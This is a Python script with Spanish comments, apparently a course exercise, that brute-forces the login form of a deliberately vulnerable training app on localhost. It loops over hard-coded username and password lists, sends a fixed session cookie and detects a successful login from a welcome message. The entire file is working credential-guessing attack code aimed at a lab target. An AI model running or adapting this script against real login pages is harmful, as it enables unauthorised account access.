import requests
import sys

# --- CONFIGURACIÓN REQUERIDA ---
TARGET_URL = 'http://localhost/vulnerabilities/brute/'

# Cookies esenciales usando el PHPSESSID proporcionado por el usuario
COOKIES = {
    'PHPSESSID': 'o3081hd2ceskopsn6sr4ilcm65',  # PHPSESSID proporcionado
    'security': 'low'                           # Nivel de seguridad bajo
}

# Cadena de Detección de Éxito, confirmada por el usuario
SUCCESS_STRING_BASE = 'Welcome to the password protected area' 
# ------------------------------

def run_bruteforce(url, user_list, pass_list, cookies, success_string):
    """Ejecuta el ataque de fuerza bruta combinatoria, usando cookies fijas."""
    print(f"[*] Iniciando ataque contra: {url} (PHPSESSID fijo)")
    session = requests.Session()
    valid_pairs = []

    print(f"[*] Usando PHPSESSID: {cookies['PHPSESSID']}")

    # PASO 1: Ejecutar la fuerza bruta (sin pasos intermedios de obtención de cookies)
    for user in user_list:
        for password in pass_list:
            # Datos del formulario (Payload - enviados por Query String/GET)
            data = {
                'username': user,
                'password': password,
                'Login': 'Login'
            }
            
            # Petición GET, enviando las cookies Fijas
            response = session.get(url, params=data, cookies=cookies) 
            
            # Detección de éxito: Buscar la parte FIJA de la cadena de éxito
            if success_string in response.text:
                # El par es válido.
                print(f"\r[+] ¡Éxito! Credenciales encontradas: {user}:{password}")
                valid_pairs.append(f"{user}:{password}")
                if len(valid_pairs) >= 2:
                    return valid_pairs
            
            # Muestra el progreso
            sys.stdout.write(f"\r[*] Probando: {user}:{password} ({len(valid_pairs)} pares válidos encontrados...)")
            sys.stdout.flush()

    print("\n[*] Ataque finalizado.")
    return valid_pairs

if __name__ == "__main__":
    # --- LISTAS HARDCODEADAS ---
    users = [
        "admin", "gordonb", "1337", "udechile", "paolo123", "martin10", 
        "messielgoat", "assadielgoat", "udechile2011", "UmejorQueColo"
    ]
    passwords = [
        "holacomo", "estasyo", "charley", "hola", "como", "estas", 
        "bien", "password", "abc123", "colocoloelpeor"
    ]
    # ---------------------------
    
    found_pairs = run_bruteforce(TARGET_URL, users, passwords, COOKIES, SUCCESS_STRING_BASE)
    
    print("\n--- Resultados (Criterio 2.20) ---")
    if found_pairs:
        print("Se encontraron las siguientes combinaciones válidas:")
        for pair in found_pairs:
            print(f"✔️ {pair}")
    else:
        print("No se encontraron credenciales válidas en los diccionarios proporcionados.")